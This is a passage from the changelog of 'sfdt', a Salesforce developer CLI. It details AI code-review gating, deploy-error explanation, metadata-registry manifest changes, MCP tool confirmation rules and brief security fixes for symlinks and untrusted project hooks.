  used to take the newest `.log` or `.txt` file of any kind under the log directory. It now takes the
  newest deploy log (`deploy*.log|txt|json` at the top of the log directory) or deploy-history entry
  (`logs/deploy-results/*.json`, read as the deploy output it holds), and when there is none it says
  so and exits 1 instead of reading a test or quality log.
- **`sfdt explain` reads the structured deploy result first** (U063). Given the output of
  `sf project deploy start|validate|report|resume|quick --json` (also after CLI warning lines, as with
  `2>&1`, or inside an sfdt deploy archive), it reports every component failure from
  `details.componentFailures` (type, name, file, line, problem), every test failure and coverage
  warning from `details.runTestResult`, and the deploy notifications, whatever their wording; an sf
  error envelope is reported by name and message. The regex catalogue now runs on pasted text, and on
  the problem text of each structured failure. The AI pass gets the failures instead of the whole JSON;
  when they are more than the provider takes on a command line, the rest is left out and counted.
  `runHeuristicAnalysis()` also returns `source` (`deploy-result` or `text`) and `structured`. A
  structured result is read whole up to 64 MB; of plain text over 512 KB only the tail is scanned.
- **`sfdt explain` knows more deploy errors offline** (U064): dependency order (`no <Type> named
  <Name> found`, `Entity of type ... cannot be found`, `INVALID_CROSS_REFERENCE_KEY`),
  `CANNOT_INSERT_UPDATE_ACTIVATE_ENTITY` (naming the trigger, flow or validation rule), Apex test
  failures in a deploy and failed assertions, and API version retirement (the Salesforce CLI's
  `API versions up to N are deprecated` and `The API version must be greater than N`, and
  `UNSUPPORTED_API_VERSION`).
- **`sfdt review --json`, `--fail-on <severity>` and `--comment`** (U061). `--json` prints one
  envelope with the reviewed and left-out files, the Code Analyzer result, the findings read from the
  review (severity, category, file, line, what, why, fix), counts per severity, the gate result and
  the review text. `--fail-on critical|high|medium|low` exits 1 when a finding is at or above that
  severity, and also when the review has no clear verdict. `--comment` (with optional `--pr <number>`) posts
  the review on the pull request through the same sink as `sfdt pr comment`. With any of the three the
  AI provider runs without blocking; an AI run that returns nothing now fails the command.
  With any of the three options the prompt also asks for one verdict, a JSON block of findings
  (`sfdtFindings`) that is the last thing in the answer; it is removed before the review is shown,
  posted or returned. The verdict is what the gate judges. When it is missing, not at the end, there
  twice, malformed (a `\u` escape in it counts as that), or contradicted by the review's finding
  headings, severity labels, Summary counts or, for an empty verdict, text under any heading but
  Summary and Notes, the review has "no clear verdict": it is still printed, a warning says why, and
  `--fail-on` fails. Severity words in ordinary sentences do not matter. `findingsReliable` in the
  JSON says whether there was a clear verdict. The gate also fails when git gives no text for a
  changed file (a NUL byte, UTF-16 or a `.gitattributes` rule makes it binary), because the review
  did not see it. Binary assets are the exception: a changed image, font, archive, media, PDF or
  Office file, `contentassets/*.asset` or `siteDotComSites/*.site` file that git calls binary is
  named as not reviewed (`binaryAssets` and `gate.notReviewed` in the JSON) and does not fail the
  gate. The gate fails when any other part of the change was not seen: a file the size cap cut or left out, a symbolic
  link or submodule (`links` in the JSON), or text that was redacted as a secret and may be code
  (`redacted`). A file moved into the package directories is sent in full.
- **`sfdt review` no longer exits 0 when it does not know the answer** (U061). It exits 1 when `git
  diff` fails (an unknown `--base`), when `--base` or `--fail-on` is empty, when git lists changed
  files but gives no diff for them (binary assets aside), when the AI provider fails, and when it reports that its answer
  was cut off (`finish_reason: length` and similar from the `http` provider), in any mode.
  `--agent` prints the review, and so does a plain run with the `http` provider; both used to be
  discarded. Changes that are all outside the package
  directories, static resources or binary assets are reported as such, not as "No changes found".
- **`sfdt review` grounds the AI pass in Code Analyzer findings** (U060). When Code Analyzer v5 is
  installed, the review first runs `sf code-analyzer run` (Recommended rules) on the changed files
  and passes the violations to the model, which is told to confirm or dismiss each one and to review
  what rules cannot see instead of hunting for rule-detectable issues. A just-in-time plugin that is
  not installed yet is not run (the review never installs it); the review then says it ran without
  rule-based findings. `--no-code-analyzer` skips the run. Violations in files the change did not
  touch are dropped, and the prompt, the console, the PR comment and the `--json` warnings say how
  many. When none of the reported violations matches a reviewed file, the result is "none could be
  matched" instead of "no violations"; failed engines and a non-zero exit code are reported too.
- **`sfdt review` sends only the package-directory diff, capped in size** (U062). Files outside the
  `packageDirectories` of `sfdx-project.json` (lockfiles, CI files, scripts) and static resources no
  longer go to the AI provider (code in a folder that is only named `staticresources`, inside
  `classes` or a bundle, still does), and the diff is capped at 96 KB by default (`--max-diff-kb <n>`, a
  whole number above 0; other values are refused before any work): whole files that do not fit are
  left out, a single larger file is cut, and the prompt names both. Providers that get the prompt as
  one command-line argument (`claude`, `gemini`, `openai`; at most 128 KB on Linux) get a lower cap
  when needed so the whole prompt fits, instead of failing; the prompt is measured as it is sent,
  after redaction (`providerPromptBytes()` in `src/lib/ai.js`), and its lists of files and metadata
  are bounded. A project in a subdirectory of the git repository is reviewed (its changes used to
  count as outside the package directories), and so is a package directory of `.`. File names are read NUL-separated from
  git and each file is diffed on its own, so names with spaces or non-ASCII characters are reviewed
  and named correctly. `promptArgumentLimitBytes()` in `src/lib/ai.js` gives that limit.
- **`sfdt explain` gives the model the current `sf` command names** (U066). The explain prompt used
  to ask the model to recall a command; it now lists the `sf` commands a deployment fix may need
  (`sf project deploy start|validate|quick|report|resume|preview`, `sf project retrieve start`,
  `sf apex run test`, `sf apex get test`, `sf org list metadata`, `sf data query`), checked against
  Salesforce CLI 2.161.16, and tells the model to name no other command.
- **`sfdt review` recommends user mode, not `WITH SECURITY_ENFORCED`** (U059). The Security rule of
  the review prompt now suggests `WITH USER_MODE` in SOQL and `AccessLevel.USER_MODE` on `Database`
  methods, and tells the model never to recommend `WITH SECURITY_ENFORCED`, which does not compile at
  API 67.0 and later and which `sfdt quality --api67` already flags. The review also gets an
  API VERSION SECURITY section built from the `apiVersion` in the `-meta.xml` of each reviewed class
  and trigger, as committed on the branch, with the project's `sourceApiVersion` for a class or
  trigger without that file: below 67.0 Apex runs in system mode by default, from 67.0 in user mode,
  and an unknown version (also a file without exactly one plain version, for example one with
  conflict markers) gets both rules. When the versions differ, the section names the files of each
  group (at most 50 per group), and the model is told to assume system mode for a file it does not
  name.

### Fixed

- **`sfdt quality` runs Code Analyzer on a Mac.** With the bash and `mktemp` of macOS the script stopped
  before the scan, or gave Code Analyzer a file name it does not accept, and the command still exited 0.
  It also stopped, on every system, in a project without a `classes` folder.
- **`sfdt quality --gate` scans a folder that differs from the package directory only in letter case**
  (`Force-App`): on a Mac or Windows both are one folder.
- **`sfdt release` works again at a terminal** (#169). Since 0.30.0 it stopped with `Prompt type "list" is
  not registered` at the first menu it showed: "Compare against" on a work branch, or the question about
  moving `[Unreleased]` on the main branch, after the manifest was written. Runs with `--yes` or `--json`,
  or without a terminal, were not affected.
- **AI answers that were asked for but never shown** (#164). With the `http` provider, or with
  `--agent`, some commands printed a heading, no answer, and ended as if all was well. The answer, or
  the reason there is none, is now shown by `sfdt explain`, `sfdt ai prompt`, `sfdt deploy --smart`
  (`--ai-fix` explanation and `--ai-deps`), `sfdt quality --fix-plan`, `sfdt manifest` and the
  changelog step of `sfdt release`. `explain` and `ai prompt` exit 1 when the AI run fails, is empty or
  is cut off. In `deploy`, `quality` and `manifest` that is a warning (in `warnings` with `--json`) and
  the exit code stays the same. The shown reason holds no API key or header value. `sfdt release` now
  says when the changelog was not changed after the AI step. The AI request of the browser extension
  gets the text of the answer instead of `[object Object]`, and an error when the run failed.

## [0.30.1] - 2026-12-27

Ships with `@sfdt/flow-core` 0.17.1 and `@sfdt/plugin` 0.30.1. The Chrome extension (0.19.0), the VS Code
extension (0.8.0) and the bridge protocol (1.5) do not change.

**Before you upgrade:** sfdt now refuses Gemini CLI older than 0.40.0, and in a project with more than one
package directory, a changed file with no metadata type in any of them now stops a manifest or smart
deploy. Details are under Security and Fixed.

### Security

- **sfdt refuses Gemini CLI older than 0.40.0** (#147). Those versions run the hooks and MCP servers of
  any project they start in, also in plan mode, so an sfdt AI command in a cloned repository could run
  that repository's commands. With the `gemini` provider, sfdt now asks you to upgrade
  (`npm install -g @google/gemini-cli@latest`); `sfdt doctor` says the same. From 0.40.0, Gemini CLI
  itself refuses a folder you have not trusted: start `gemini` in the project once to trust it. If you
  turned its Trusted Folders setting off, a project's hooks still run.
- **`nodemailer` 10.6.11 or later**, for GHSA-ppgq-hq5v-jvjg: a malformed address could be read as an
  address at another domain. sfdt takes its addresses from your own configuration, so the risk was low.
- **`sfdt changelog` and `sfdt release` no longer write through a symlink.** A cloned repository could
  commit `CHANGELOG.md`, `CHANGELOG.md.backup` or a release notes file as a link to a file such as
  `~/.zshrc`, and sfdt wrote changelog text or AI text into it. A linked changelog is now refused, also when
  it points inside the project; `sfdt release` warns and leaves it as it is. The manifests and the README of
  `sfdt release`, the files of `sfdt manifest` and `sfdt pr-description --output`, and what the dashboard saves
  (release notes, changelog, manifests), are refused the same way.
- **`sfdt explain` no longer reads a log through a symlink**, which could send a private file to your AI
  provider. If your `logs` folder is a link to a place outside the project, pipe the log in with
  `--from-stdin`.
- **The dashboard does not load remote images.** An image address in an AI analysis on the Explain page
  could send data to another site.

### Fixed

- **A component that is still on disk is no longer deleted because git does not list it.** A class moved to
  a place that git ignores, that is not committed yet, or that is behind a symlink or submodule was listed
  for deletion by `sfdt manifest`, `sfdt deploy --smart` and `sfdt release`. Now sfdt also looks for it on
  disk in every package directory, holds back that component only, and names where it is. A symlink that
  leads nowhere, or a submodule that is not checked out at its commit, holds back every deletion of that run.
- **A change in a package directory other than the default one is no longer left out** (#153). In a
  project with more than one package directory, `sfdt manifest`, `sfdt deploy --smart`,
  `sfdt pr-description`, the component list of `sfdt review` and the dashboard's "Build manifest from git
  diff" counted a changed file only when its path contained the default source path or the text
  `force-app/`. Additions, changes and deletions elsewhere were dropped without a word: a smart deploy
  reported success without them, and `sfdt manifest` said "No metadata changes detected". They now
  compare every package directory of `sfdx-project.json`, each matched as a whole folder (`pkg` is not
  `pkg2`), and a component moved from one package directory to another is redeployed from its new
  place. A project whose one package directory is a top-level folder, written as
  `force-app`, gives the same output as before. What to know when you upgrade:
  - A changed file with no metadata type in one of those other package directories now stops a manifest
    or a smart deploy, as it already did in the default one. Add it to `.forceignore` if it is not
    metadata.
  - A package directory is compared as written, no longer as its first folder: with `packages/a` and
    `packages/b`, or the single package directory `force-app/main/default`, a changed file in another
    folder below `packages/` or `force-app/` is out of scope. A deploy from a manifest could not send it.
  - Deletions are still judged over the whole first folder: a removed component that is still in the
    source under `packages/` or `force-app/`, in a package directory or beside one, is not deleted and
    is named with the reason, also when it was moved there. `sfdt release` now does the same. A copy in a
    top folder that holds no package directory (`unpackaged/`) does not keep a deletion back. Until now
    it did when a package directory was written with `./` or `../` in front: `./force-app` now gives the
    same result as `force-app`.
  - A package directory outside the project folder (`../shared`) is left out of the comparison: these
    commands go on with the others and warn once, naming it (with `--json`, in `warnings`). Changes
    there are not compared, and a component it holds is not deleted, as before: a class or a label
    removed from the project and still in that directory, or moved there, stays out of the destructive
    manifest. When git cannot list that directory (it is outside the git repository) or lists no file
    in it, no deletion of that run is decided: every removed component is named with the reason (code
    `source-unlisted`) and none is deleted, where these commands used to stop with a git error. They
    stop when no package directory is inside the project. `sfdt quality --gate` still stops on such a
    directory.
  - `--package <name>` can now hold back more deletions: a component removed from the named package
    and still in another package directory (`.` and one outside the project included), or in a folder
    beside one, is not deleted.
  - `sfdt release` now stops on a labels file beside a package directory that cannot be read, as
    `sfdt manifest` does: a label removed elsewhere may still be in it. It
    also keeps, or holds back, deletions for a package directory outside the project. While git has no
    file in that directory, no deletion is listed, unless a release that includes the directory emptied it.
  - With `packageDirectories: []` the top folder of `defaultSourcePath` is compared, as before.
- **The dashboard's AI chat works again with the Claude provider** (#144). sfdt started Claude Code with
  an option it no longer accepts, without one it requires, and could not read the format it now streams
  text in, so every question ended in an error. The answer now streams as it is written and appears once,
  Claude no longer waits three seconds for input before it starts, and a failure that Claude reports,
  such as an expired sign-in, or a run that ends without an answer is shown as an error.
- **`sfdt flow map` no longer shows the test results of another flow with the same name.** A local
  `Sync` and a packaged `pkg__Sync` could show each other's results. A result now belongs to a flow by
  its definition id; the name is used only when an id is missing (#145).

### Changed

- `@salesforce/source-deploy-retrieve` 13.20.0, which adds the metadata type `SchedulingPolicy`, and
  `glob` 15.0.10.

## [0.30.0] - 2026-12-26

Ships with `@sfdt/flow-core` 0.17.0, `@sfdt/plugin` 0.30.0, the Chrome extension 0.19.0 and the VS Code
extension 0.8.0. The bridge protocol moves from 1.4 to 1.5.

**Before you upgrade:** it needs Node.js 22.19.0 or later, a changed file with no metadata type now stops
a manifest or smart deploy, and `sfdt plugin create`, `sfdt deploy --managed` and the legacy test tools
are gone. Details are under Changed and Removed.

### Security

- **A project's own Claude Code settings no longer load when sfdt starts Claude.** AI commands
  (`sfdt review`, `sfdt explain`, the dashboard's AI features, the deployment assistant's PR summary) ran
  `claude` in the project folder with that project's `.claude/settings.json`, so a hook in a cloned
  repository could run a command as you. sfdt now passes `--setting-sources user`: your own settings
  still apply, but the project's settings, hooks, `.mcp.json` and `CLAUDE.md` are not loaded. Update Claude Code if it
  reports an unknown option.

### Deprecated

- **The Chrome native messaging host and `sfdt extension install-host`** (V18, V22, DEC-09) are
  deprecated and will be removed in a future release. `sfdt ui` on localhost is the supported way for
  the Chrome extension to reach sfdt. Nothing is removed yet: `install-host` still works and prints one
  deprecation notice on stderr (and a warning in the `--json` envelope). Only a custom build of the
  extension with Chrome's `nativeMessaging` permission can use an installed host, and it still can; the
  published extension does not request that permission. `sfdt extension status` and `uninstall-host`
  stay available after the removal; they no longer depend on the host's own code. The install banner
  and `sfdt doctor` no longer recommend the host.
- **`sfdt skills export --target cursor | codex | windsurf`** (U168) are deprecated aliases of the
  new `--target agents`. They still work: each writes the `agents` layout and prints one deprecation
  line on stderr (and a warning in the `--json` envelope). Use `--target agents`.
- **The `sf-lwc` and `sf-apex-review` agent skills** (V12, DEC-11) are deprecated and will be
  removed in a future release. Nothing is removed yet: both still ship in the skills pack. Each now
  opens with a line pointing to Salesforce's replacement skill (`experience-lwc-generate` and
  `platform-apex-generate`, from `npx skills add forcedotcom/sf-skills` or, in Claude Code,
  `/plugin install salesforce-development@claude-plugins-official`) and carries the deprecation
  notice. The six sibling skills that handed off to `sf-apex-review` by name (`sf-deploy`,
  `sf-data`, `sf-org-audit`, `sf-pmd-scan`, `sf-flow-review`, `sf-test`), and `sf-lwc`, now hand
  off to an Apex review with Salesforce's Apex skills or `sfdt review` instead.

### Changed

- **Metadata types and members now come from the Salesforce metadata registry** (X1: U007, U009,
  U010, U011, U014, U026, U042, U051, U053, U055, V02, V06). `sfdt manifest`, `sfdt deploy --smart`,
  `sfdt retrofit`, `sfdt release`, `sfdt compare`, `sfdt pr-description` and the dashboard's manifest
  pages resolve source files with `@salesforce/source-deploy-retrieve`, the library the Salesforce
  CLI uses, in place of sfdt's own suffix table. What changes for you:
  - **A changed file with no metadata type is an error, not a warning.** `sfdt manifest`,
    `sfdt deploy --smart`, `sfdt retrofit`, `sfdt release` and the dashboard's "Build manifest from
    git diff" (HTTP 422) list the files, write nothing and exit 1. Before, the file was left out and
    the deploy went ahead without it. If the file is not metadata, add it to `.forceignore`.
    `sfdt pr-description` lists such files in its prompt and carries on.
  - **A changed file of a type no manifest can list is an error too.** The registry keeps four Data
    Cloud types (`DataspaceMember`, `DataModelObjectMapping`, `DataModelObjectRelationship`,
    `SecondaryIndex`, the files of a `d360` folder) out of every `package.xml`: the Salesforce CLI
    sends them only in a deploy from source. A manifest would leave them out, so the same commands
    name the files and their type, write nothing and exit 1.
  - **`.forceignore` is honoured.** Ignored files, dotfiles and `__tests__/` are left out of
    manifests and of the local side of `sfdt compare`.
  - **Every type the Salesforce CLI deploys is mapped**, including `CompactLayout`, `ListView`,
    `AiAgentDefinition`, `AiAgentDefinitionVersion` and `UIBundle`. Types the old table skipped now
    appear in manifests, and `sfdt compare` no longer reports them as target-only.
  - **Member names follow `package.xml`.** Folder items are `Folder/Name`, a folder's own file is
    listed under its content type (report and dashboard folders with a trailing slash), a bot
    version is `Bot.v1`.
  - **Renames and partial deletes.** A git rename that gives a component a new name puts the old
    member in `destructiveChanges.xml`. Deleting one file of a bundle that still exists redeploys
    the bundle and no longer deletes it. An LWC or Aura folder that the change leaves with only
    `__tests__/` or ignored files is a deleted bundle; so is a static resource folder when the
    `.resource-meta.xml` beside it is deleted too.
  - **A member is deleted only when nothing at the head ref can be that component.** Before a
    member goes to `destructiveChanges.xml`, the source at the head ref is read with the Salesforce
    library across every package directory of `sfdx-project.json`, once as a deploy reads it and
    once with the files `.forceignore` names. The member is not deleted when the library still
    finds a component of that type and name, a child of it (an object whose fields remain) or a
    member of it (a folder that still holds a report); when a file at the head ref ends with the
    path of one of its removed files (`card/card.js`, `Account/fields/Tier__c.field-meta.xml`),
    wherever that file lies, so a component moved to a folder the library cannot place is not
    deleted either; or when the library cannot read the source. Names are compared without regard
    to case, URL-encoding (`%28`), Unicode form or the project's namespace prefix, so a rename that
    changes only the case of a name deletes nothing. One exception: files left in an LWC, Aura or
    static resource folder that the change removed every deployable file from (see above) keep
    nothing. That exception is for the bundle of that folder only: another component of the
    same type whose files lie in such a folder, for example one the same change moved there, is not
    deleted.
  - **A removed component that is not deleted is reported, one line each with the reason**: on the
    terminal by `sfdt manifest`, `sfdt deploy --smart` and `sfdt release`, in the `notDeleted` field
    of their `--json` envelopes (`type`, `member`, `code`, `reason`, `path`), in the release README,
    in the answer of the dashboard's "Build manifest from git diff" and on its pages, in the VS Code
    smart deploy summary and in the prompt of `sfdt pr-description`. To remove such a component from
    the org, delete what is left of it in the source, or delete it in the org yourself.
  - **File names are read exactly.** Git is asked for NUL-separated paths, so a name with accents,
    spaces, quotes, backslashes or tabs is the member name the file has, and a project in a
    subdirectory of the repository reads its own tree. When the diff and the file list of a ref
    disagree, or a ref cannot be listed, the command fails and writes nothing.
  - **Custom labels are individual members.** A changed `CustomLabels` file contributes the
    `CustomLabel` members that were added or changed; a removed label goes to
    `destructiveChanges.xml`. A retrofit commit with labels, compact layouts and list views now
    deploys in full.
  - **Suffixes that were never Salesforce's stop matching** (for example `.customMetadata-meta.xml`;
    the real one is `.md-meta.xml`).
  - **Dashboard.** The Manifest Builder and Manifests type pickers list the types present in your
    source (`GET /api/manifest/types`), and local member lists cover every type.
- **`sfdt release` generates its manifests with the JS engine** (U051, U053, V06), no longer with
  `scripts/core/generate-release-manifest.sh`. Flags, the `sfdt_release` MCP tool and the
  `rl-<version>` file names are unchanged, and the output is byte-identical for the types the script
  knew (a parity test runs both). Differences:
  - The script asked "Continue? (y/n)" when changed files had no metadata type, and one keypress
    released without them. That is now an error; nothing is written.
  - The README's deploy commands name the files the release wrote. With `--package <name>` or
    `manifestLayout: subpath` the script named a file that did not exist.
  - A run that asks nothing (`--yes`, `--no-commit` without a terminal, `--json`; see U052 under
    Added) gives the engine fixed answers: the suggested next version, the branch's divergence
    from `main` on a work branch, the whole source when there is no release tag, and the move of
    the Unreleased changelog entries. A release with no changes is an error there.
  - Declining a release with no changes ends the command. The script exited 0 and the command
    carried on into the git workflow with the version `latest`.
  - The version taken from the script could start with a terminal escape sequence, which ended up
    in the release-notes file name. The engine returns the plain version.
  - Members are in the same order on every machine. The script used the system `sort`, so the
    order depended on the locale.
  - The script and the bash libraries it sourced (`scripts/lib/metadata-parser.sh`,
    `scripts/lib/git-utils.sh`) still ship, marked superseded, and go in a later release.
- **New runtime dependency: `@salesforce/source-deploy-retrieve` ^13.18.0** (Apache-2.0). It adds
  about 230 packages (about 51 MB installed) to a global install. It is loaded only by commands
  that map files, so the start-up time of other commands is unchanged. Through `@salesforce/core`
  and `@jsforce/jsforce-node` it depends on `undici` 8, which declares `node >=22.19.0`; the
  minimum Node.js version moves up to match (next entry).
- **The minimum Node.js version is now 22.19.0** (was 22.15.0). `undici` 8, a dependency of the
  Salesforce deploy library above, requires it. `engines.node` of `@sfdt/cli` and `@sfdt/plugin`,
  `sfdt doctor` (which warns below 22.19.0), `install.sh`, the GitHub Action's error message, the
  `--node` help of `sfdt ci init` and `sfdt monitor schedule`, and the docs say 22.19. The
  Salesforce CLI's own floor (22.20, or 24.5 on the 24 line) is still checked by `sfdt doctor` as a
  separate warning. Generated CI workflows and the Action keep `22` as the default, which resolves
  to a current 22.x release.
- **MCP tools return the CLI's JSON envelope and mark failures as errors** (U159, U167).
  `sfdt_deploy`, `sfdt_quick_deploy`, `sfdt_validate`, `sfdt_preflight`, `sfdt_manifest_from_git`,
  `sfdt_release` and `sfdt_test` returned `{ exitCode, stdout, stderr }`; they now return
  `{ status, result, warnings }`, or `{ status, message, data, … }` with `isError: true` when the
  command failed. The text of a deploy or validation is in `result.output` (`data.output` on
  failure), and `jobId` and `validated` of `sfdt_validate` are in `result`. Every other tool now
  sets `isError: true` when its command failed; before, the failure was returned as an ordinary
  result. Output that is not JSON is an error that holds the raw text.
- **MCP tools either read or write, never both by argument** (U156). An old call of the other half
  is refused, runs nothing and names the tool to use:
  - `sfdt_deploy` no longer takes `dryRun`; `sfdt_validate` now also takes `smart`, `deltaBase`,
    `deltaHead` and `destructiveTiming`. The plugin's confirmation hook therefore asks about every
    `sfdt_deploy` call, with `dryRun: true` as well.
  - `sfdt_apex_trace` starts and stops; `sfdt_apex_trace_list` lists.
  - `sfdt_scratch_pool` fills; `sfdt_scratch_pool_status` shows the pool.
- **MCP `sfdt_release` writes files and nothing else by default** (U159). `commit: true` also
  commits them and `tag: true` tags that commit. It never pushes or deploys.
- **MCP calls that write to an org need more than `confirmExecution`** (U155, U158). A call that
  passed only `confirmExecution: true` is now stopped unless sfdt can confirm that the org is a
  sandbox or scratch org: before every such call it asks the org (#130). A client that supports elicitation shows the person a question that
  names the org; for any other client the call must repeat the org alias in `confirmOrg`, which the
  model can also write itself (`docs/MCP.md`, "Who confirms a write"). This applies to 18 tools,
  among them `sfdt_deploy`, `sfdt_record_edit`, `sfdt_data_import` and `sfdt_apex_run`; a dry run is
  not asked about. A call the client cancels or stops waiting for before the answer runs nothing. The `production` argument is gone and has no effect when sent. The CLI commands
  are unchanged.
- **MCP calls are checked against the declared arguments** (U154). A wrong type (`"false"` for a
  boolean), a value outside an enum, a missing required argument and a text that begins with `-` are
  refused before anything runs; before, `check: "--notify"` of `sfdt_monitor` became an option of the
  command. Notes, inline Apex and field values may begin with `-`, and so may the `replay` codes
  `"-1"` and `"-2"` of `sfdt_events_tail`. A tool that changes something also refuses an argument it
  does not have.
- **`sfdt retrofit --json` and `sfdt pr comment --json` print the sf-style envelope** (U159). The
  fields they printed are now in `result`, or in `data` when the command failed (`ok` and `error`
  included), and progress goes to stderr. For `retrofit`, `deployed` is now true only after a real
  deploy; it was also true after a validation and after a deploy that failed. A failed deploy or
  validation is an error, with or without `--json`, and so is a retrofit for which no metadata type of
  the source org could be listed, or whose components could not be retrieved; before, both ended as
  "Nothing to retrofit". When only a part could be listed or retrieved, the run goes on with a warning.
- **`sfdt quality --fix-plan` starts no AI session without a terminal** (U154). Without one, or with
  `SFDT_NON_INTERACTIVE=true`, it asks once and prints the plan. MCP `sfdt_quality` with `fixPlan`
  returns it in `output`.
- **`sfdt manifest` starts no AI session without a terminal** (U013). With `features.ai` on, the
  dependency check used to open an interactive AI session in CI and under the MCP server too.
  Without a terminal, or with `SFDT_NON_INTERACTIVE=true`, it now runs only with `--ai-cleanup`,
  asks once and prints the answer. At a terminal nothing changes.
- **Chrome extension: Flow Trigger Explorer Enhancer is now a view of Trigger Conflicts** (V17). A
  `sfdt feature-flags` entry for the old id `flow-trigger-explorer-enhancer` switches off
  `trigger-conflicts` for one minor release.
- **`sfdt doctor` mentions the native messaging host only when one is installed** (U185). It then
  warns that the host is deprecated and says how to remove it; before, it warned when none was installed
  and recommended installing one. With no host installed the extension group has three checks, so a
  consumer of `doctor --json` no longer finds a `native messaging host` entry.
- **`sfdt flow conflicts` reads trigger order** (U096, U149). Each group lists its flows in the
  sequence Salesforce documents (1 to 1,000, then flows without a value, then 1,001 to 2,000, ties by
  API name) and is flagged only when a flow has no order of its own there: none set, a shared value, an
  order or paths that could not be read, only scheduled or asynchronous paths, or a before-delete flow
  (Salesforce documents no order for those). Groups whose flows all have their own value and are known
  to have an immediate path are still listed, but not flagged. The JSON report
  gains `flaggedGroups`, `unplacedFlows` and, per group, `flagged`; each flow gains `apiName`,
  `triggerOrder`, `orderIssue`, `scheduledPaths` and `entryCriteriaRead`. `totalGroups` and
  `totalFlowsInConflicts` still count every overlap. A flow whose definition the org does not return
  (typically from a managed package) used to be dropped silently; it is now listed in `errors` and
  compared from its `FlowDefinitionView` row. The dashboard's Flows page shows the same: it marked
  every flow "Missing Order Flag" before, whatever its order. `@sfdt/flow-core` holds the one
  implementation; its existing types are unchanged. Three things follow from what the org can tell:
  - An after-save flow whose definition was not read keeps its group flagged (`scheduledPaths: null`,
    and `orderIssue: "pathsUnread"` when it has a value of its own): it may have only scheduled or
    asynchronous paths, on which trigger order has no direct effect. The report says to check it in
    Salesforce's Flow Trigger Explorer. A before-save flow cannot have such paths, so an unread one
    does not flag its group for that reason.
  - Flows are grouped by the API name of their object, never by its label. A flow whose object the org
    does not name is in `unplacedFlows` when it may share a trigger with another flow.
  - `flowId`, `apiName` and `unplacedFlows` hold the full API name, so the `flowId` of a flow with a
    namespace changes from `Name` to `ns__Name`. `errors` entries for a flow gain `apiName`.
- **`sfdt flow map` lists flows without a trigger order between 1,000 and 1,001** (U096), where
  Salesforce runs them. They were listed after every flow with a value. Ties and names use the full API
  name, with the namespace: each flow gains `apiName`, and `unsetOrder` and `duplicateOrders` list it.
- **A successful bridge `deploy` no longer forwards the raw `sf` output.** The response's
  `data.stdout` carried the first 4000 characters of `sf project deploy start --json`, which
  include the instance URL, the deploying user's record id and absolute local paths. After a
  successful deploy it is now an empty string; `status`, `deployId`, `summary` and the component
  counts are unchanged. A deploy that did not succeed still carries it, because the Salesforce
  CLI's error message is nowhere else in the response. The extension never read the field, and
  the bridge protocol version is unchanged.
- **`sfdt agent-test` names scorers by type** (U084). Agentforce Studio scorer statuses are read in
  any letter case (`Pass`, `pass`) and legacy (Testing Center) results only as exactly `PASS`, as the
  Salesforce CLI compares each. Each Studio scorer is now identified by the `evaluationType` inside
  its `scorerResponse` (`evaluator.task_resolution` reads as `task_resolution`), not by its display
  name, falling back to the name when there is none.
- **`sfdt agent-test` runs both kinds of agent test** (U085). `--spec` takes an `AiTestingDefinition`
  (Agentforce Studio) as well as an `AiEvaluationDefinition` (Testing Center) API name, and the new
  `--test-runner agentforce-studio|testing-center` is passed to `sf agent test run`. The GUI Agent
  Test page offers the runner and names both types. The VS Code extension runs each definition file
  with the runner that matches its type.
- **`sfdt skills export` writes one folder per skill instead of flattened rules files** (U168).
  The new `--target agents` writes `.agents/skills/<name>/`, which Codex, Cursor and Windsurf
  document as a skills folder (this is taken from their documentation and was not tested with
  those agents),
  and an sfdt block in `AGENTS.md` that lists the skills; text outside the
  `<!-- sfdt:begin -->` / `<!-- sfdt:end -->` markers is left alone. Only a marker on a line of its
  own outside a code fence counts, and fences are read as CommonMark reads them, inside list items
  and block quotes too (a fence opened after a list marker, or after a tab inside a list item); a
  begin with no end, an end with no begin, two blocks, or a file
  ending inside an unclosed fence stops the export with an error and nothing is written, in
  `AGENTS.md` and `llms.txt` alike. A byte order mark at the start of the file is kept and is not
  part of line 1. A lone carriage return, U+2028, U+2029, a form feed, an invisible character, a
  no-break space or a braille blank (U+2800) that changes which lines read as markers or code
  fences also stops the export, and so does anything else that leaves it uncertain whether a marker
  is inside a fence: a fence that only looks like one (indented as code, or left open when its list
  item ends), a fence inside an HTML block, a marker inside `<pre>`, `<script>`, `<style>`,
  `<textarea>` or an HTML comment opened on a line above it, and the few lines Markdown parsers
  read differently. A fence left open inside a list item at the end of the file is refused with
  the line where it opens (G14). `docs/USAGE.md` lists them.
  `.cursorrules`, `.codexrules`
  and `.windsurfrules` are no longer written; when one is left from an earlier export it is kept and
  a note on stderr (and a warning under `--json`) says it is no longer written. `--target claude`
  writes only `.claude/skills/`: it no longer writes `.clauderules` or `.claudecode.json`, and when
  one is left from an earlier export it is kept with the same note. The VS Code "Agent Skills" menu now
  offers Claude Code and Codex / Cursor / Windsurf exports.
- **`sf-data` and `sf-scratch-org` agent skills cut to their sfdt layer and a short raw-`sf`
  fallback** (U144, U145, V16). Both keep their names. `sf-data` now opens with the `sfdt data`
  commands (`list`, `export`, `import`, `load`), states that where Salesforce's
  `salesforce-development` plugin is installed its skills own raw data writes, and adds
  `sf data export bulk` to the fallback; its SOQL guidance is a short checklist. `sf-scratch-org`
  keeps the `sfdt scratch` routing and pool, adds an optional snapshot recipe
  (`sf org create scratch --snapshot`, not presented as the default), and drops the generic user
  and data recipes. The confirm-the-org wording before deletes and anonymous Apex stays.
- **`sf-org-audit` agent skill runs Code Analyzer and names the current checks** (U120, U121).
  Phases 2, 3 and 5 now run `sf code-analyzer run` (or `sfdt quality --output-file` in an sfdt
  project) and keep the grep heuristics only as the fallback when Java or Python is missing. The
  fast path names the 18 `sfdt audit` checks and the 9 `sfdt monitor` checks. `sfdt monitor backup`
  is no longer in its list of audit commands: the skill describes it as a separate command, for when
  the user wants a copy of the org's metadata, and says that the copy can be partial (`warn`).
- **`sf-test`, `sf-pmd-scan` and `sf-flow-review` agent skills point to Salesforce's skills** (U108,
  V11). `sf-test` keeps its `sfdt test` / `sfdt coverage` routing and its four `sf apex run test` recipes; its sample classes,
  coverage-gap list and TestDataFactory code became a short standards checklist that names
  Salesforce's `platform-apex-test-run` and `platform-apex-test-generate` skills. `sf-pmd-scan` names
  `dx-code-analyzer-run` and has a shorter sample ruleset; `sf-flow-review` keeps its Flow checklist
  in full. Every skill keeps its name.
- **`sf-deploy` agent skill: generic `sf` recipes cut to a short fallback** (U050, V05). The skill
  keeps its name, its routing to `sfdt preflight`, `sfdt deploy --smart` and `sfdt rollback`, and the
